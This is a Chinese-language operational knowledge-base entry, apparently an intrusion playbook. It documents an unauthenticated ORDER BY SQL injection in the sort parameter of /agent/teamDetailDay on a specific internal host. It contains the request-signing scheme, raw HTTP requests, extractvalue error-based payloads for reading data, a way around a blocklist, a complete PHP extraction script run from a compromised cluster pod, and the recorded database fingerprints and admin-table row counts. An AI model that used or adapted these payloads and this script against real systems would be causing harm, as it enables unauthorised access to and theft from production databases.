# 内网 10.99.169.136:8784 /agent/teamDetailDay —— sort 未授权 ORDER BY 注入（报错回读 + 跨库只读）

> 技术底座（签名口径、通用 Python 骨架、黑名单边界）见 **KB 590**
> `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；
> 同族按实例记录见 KB 688（jeet77）、636（Y1）、640（T1）、643（MPL）、668（ie777acc）、691（CF /api 形态）、693（AWS ALB 虚站）。
> 本条只记 **内网 10.99.169.136:8784 这个 Workerman 明文网关实例** 的差异、指纹与数据面结果。

## 0. 本实例的差异（先看这条）

| 项 | 本实例 | 同族其它实例 |
|---|---|---|
| 位置 | **纯内网 10.99.169.136，仅 8784/TCP 开放，明文 HTTP 无 TLS** | 公网域名 + CF / AWS ALB |
| 访问前提 | **必须从内网 vantage（EKS pod / 跳板）发起**；本机桌面出口打不到 10.99.0.0/16 | 公网可达，需选不被 CF 1006 拦的出口 |
| 网关 | Workerman 明文网关，与 cc-account-api 同源根 | webman + nginx/ALB |
| 路由 | `POST /agent/teamDetailDay`（根级，**无 `/api` 前缀**） | 多为 `/api/agent/teamDetailDay` |
| MySQL | 8.0.42，hostname `ip-172-30-0-203` | 8.0.42 / 8.0.43 / 8.0.44 |
| 库集规模 | **178 个 schema**（共享 RDS 大实例） | 8~18 个 |
| 默认库 | `p1_cc-pay-center` | `cc-pay-center` / `p6_cc-pay-center` |

判路由的快速方法：未注册路径 `GET /app/` → `200/31B {"code":100}`（阴性对照）；
根级 `/agent/teamDetailDay` 能进业务逻辑。若 `/api/*` 全为 31B code100，说明本实例**没有 `/api` 前缀**。

## 1. 前置条件

- 能从内网直连 `10.99.169.136:8784`（TCP，**无 TLS**，必须写 `http://`）。
- **无需**账号 / 会话 / Cookie / Token。
- 无需 uid 真实存在：注入发生在 ORDER BY 解析期，`list` 为空不影响判定。
- 应用 debug 开启是本条“一发回读”的关键；debug 关闭时只能改布尔/时间盲。
- 该入口的最大价值：**不经过 Cloudflare**，是同一后端在内网的第二条未授权数据面。

## 2. 签名口径（唯一鉴权点，可离线计算）

```
query: ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e     # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
       例 ms=AUTO, uid=64099670, search=0
       => 97b124c04a83cfde5404e85c185bafdc
```

- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign。
- 顺序必须是 `ms,uid,search`；写错 → `sign err`。

## 3. 三发最小复现

### 3.1 基线（必做）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: 10.99.169.136:8784
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200` / 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort 为 `desc'`）

```
...&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500` / 7634B：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

判据：**500 + 1064 + 回显里能看到拼进去的 `desc'` / 绝对路径**，三者同时成立。

### 3.3 读数（extractvalue → 1105 XPATH）

```
sort=desc,extractvalue(1,concat(0x7e,substr((version()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((database()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select @@hostname),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select count(*) from information_schema.schemata),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select concat_ws(0x7c,
   (select count(*) from `p1_cc-admin-api`.system_user),
   (select count(*) from `p1_cc-admin-api`.system_oper_log))),1,31)))
```

回显形态：

```
500  General error: 1105 XPATH syntax error: '~p1_cc-pay-center'
```

要点：
- `0x7e`（`~`）作分隔标记，从报错串里取 `~` 之后内容。
- **单发最多约 31 字符**，长内容用 `substr(expr,N,31)` 递增 N（N 从 1 开始）。
- 多个标量用 `concat_ws(0x7c,...)`（`0x7c` = `|`）合并，省请求。
- 部分实例会黑名单 `@@` / `user()` / `load_file(`（静默回落 200 空 list），此时改走
  `performance_schema.global_variables`（variable_name 用十六进制，如 hostname=`0x686f73746e616d65`）。

## 4. 本实例实测指纹（2026-11-06，全程只读）

| 查询 | 回显 |
|---|---|
| `version()` | `~8.0.42` |
| `database()` | `~p1_cc-pay-center` |
| `@@hostname` | `~ip-172-30-0-203` |
| `count(*) from information_schema.schemata` | `~178` |
| `` `p1_cc-admin-api` `` | 266 表；system_user 193 行；system_site_config 7 行；system_oper_log 3017 行 |

库名带连字符，引用必须加反引号：`` `p1_cc-admin-api`.system_user ``。

### 这个 IP 段的意义

`ip-172-30-0-203` 落在 172.30.0.0/16 生产网段，与同族已知的 `172-30-0-6 / .24 / .101 / .123 / .160 / .250`
不是同一实例 —— 是**另一套独立生产 RDS**，行数/账号/数据必须在目标上重新读，不能套用其它品牌结论。
178 个 schema 说明这台 RDS 被多套业务共用，跨库只读的面比其它实例大一个量级。

## 5. 从内网跳板/pod 发起的 PHP stream 骨架

本环境可用 vantage 是 EKS 租户 pod（PHP 8.2，uid=0）——该 pod 无外网直连能力，但能到 10.99.0.0/16。

```php
<?php
$host = "10.99.169.136";
$port = 8784;
$path = "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e";

function probe($sort, $uid = "64099670", $date = "2026-11-06", $ms = "AUTO", $search = 0) {
    global $host, $port, $path;
    $body = "uid=$uid&date=$date&agent1=0&agent2=0&field=3&sort="
          . rawurlencode($sort) . "&page=1&search=$search&ms=$ms&sign="
          . md5("$ms,$uid,$search");
    $ctx = stream_context_create(["http" => [
        "method"  => "POST",
        "header"  => "Content-Type: application/x-www-form-urlencoded\r\n"
                   . "Content-Length: " . strlen($body) . "\r\n",
        "content" => $body,
        "timeout" => 25,
        "ignore_errors" => true,          // 500 也要拿 body
    ]]);
    $r = @file_get_contents("http://$host:$port$path", false, $ctx);
    $code = 0;
    if (isset($http_response_header[0])
        && preg_match('#\s(\d{3})\s#', $http_response_header[0], $m)) $code = (int)$m[1];
    usleep(400000);                        // 串行 ≥400ms
    return [$code, (string)$r];
}

function q($expr, $off = 1, $step = 31) {
    $out = "";
    while (true) {
        [$code, $txt] = probe("desc,extractvalue(1,concat(0x7e,substr(($expr),$off,$step)))");
        if (strpos($txt, "XPATH syntax error") === false) return $out;
        if (!preg_match("/'~([^']*)'/", $txt, $m)) return $out;
        $out .= $m[1];
        if (strlen($m[1]) < $step) return $out;
        $off += $step;
    }
}

[$c, $b] = probe("desc");   echo "baseline: $c " . strlen($b) . "B\n";
[$c, $b] = probe("desc'");  echo "inject  : $c " . substr($b, 0, 200) . "\n";
echo "version : " . q("select version()")    . "\n";
echo "db      : " . q("select database()")   . "\n";
echo "host    : " . q("select @@hostname")   . "\n";
echo "schemas : " . q("select count(*) from information_schema.schemata") . "\n";
```

执行方式（本环境）：把脚本放到 `app/data/tasks/<task>/`，经 pod 内的 crontab/PHP 执行器跑，
或直接用 pod 里的 php CLI。**不要从本机桌面直接 curl 10.99.x**（会被 TUN/代理改写）。

## 6. 判据与证伪

- 成立：基线 `200/53B`；`sort=desc'` → `500 + 1064` 且回显含 `desc' limit`；
  extractvalue 有 `'~...'` 回显且多次取值互不相同。
- 不成立：`sort=desc'` 仍 `200` 正常 list（参数未进 SQL）；或 extractvalue 无 XPATH 回显
  （debug 关闭 / 函数被过滤）；或 `database()` / `@@hostname` 与上表不符。
- 误报排除：`sort=desc,1` 与基线逐字节同形，而 `sort=desc'` 必 500 —— 合法追加项 vs 单引号做对照。
- vantage 有效性对照：同 pod 连 `10.255.255.1:1` 应超时；`GET /app/` 应 31B `{"code":100}`。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 连接超时 / 不可达 | 用了本机桌面出口；必须从内网 pod/跳板发起 |
| TLS 握手失败 | 本实例是明文 HTTP，写 `http://10.99.169.136:8784`，不要 https |
| 404 或 31B `{"code":100}` | 前缀不对：根级 `/agent/teamDetailDay`，不要加 `/api` |
| 400 `sign err` | body sign 缺失或顺序错（必须 `ms,uid,search`）；query 用 `md5("")` |
| `200` 空 list 以为打不动 | 先加单引号；仍 200 说明踩了应用层黑名单，改 `performance_schema` 绕 `@@` |
| 500 但看不到 SQL | debug 关闭，改布尔/时间盲，或放弃该点 |
| 只回 31 字符 | 正常，用 `substr` 分段 |
| 读数被截断 / 为空 | 漏了反引号（库名带 `-`）、或忘了 `substr` |

## 8. 纪律与边界

- 只读（SELECT / extractvalue），不写库、不建表、不碰管理前端。
- **不读口令哈希 / TOTP 种子正文**；本轮 `system_site_config` 列名未取到、面板 URL 未读出。
- 结果脱敏：账号哈希、TOTP 种子、面板域名、token 不原样落报告正文。
- 串行 ≥400ms/发，单点总量控制在几十发内，报错页 7KB+ 不要并发。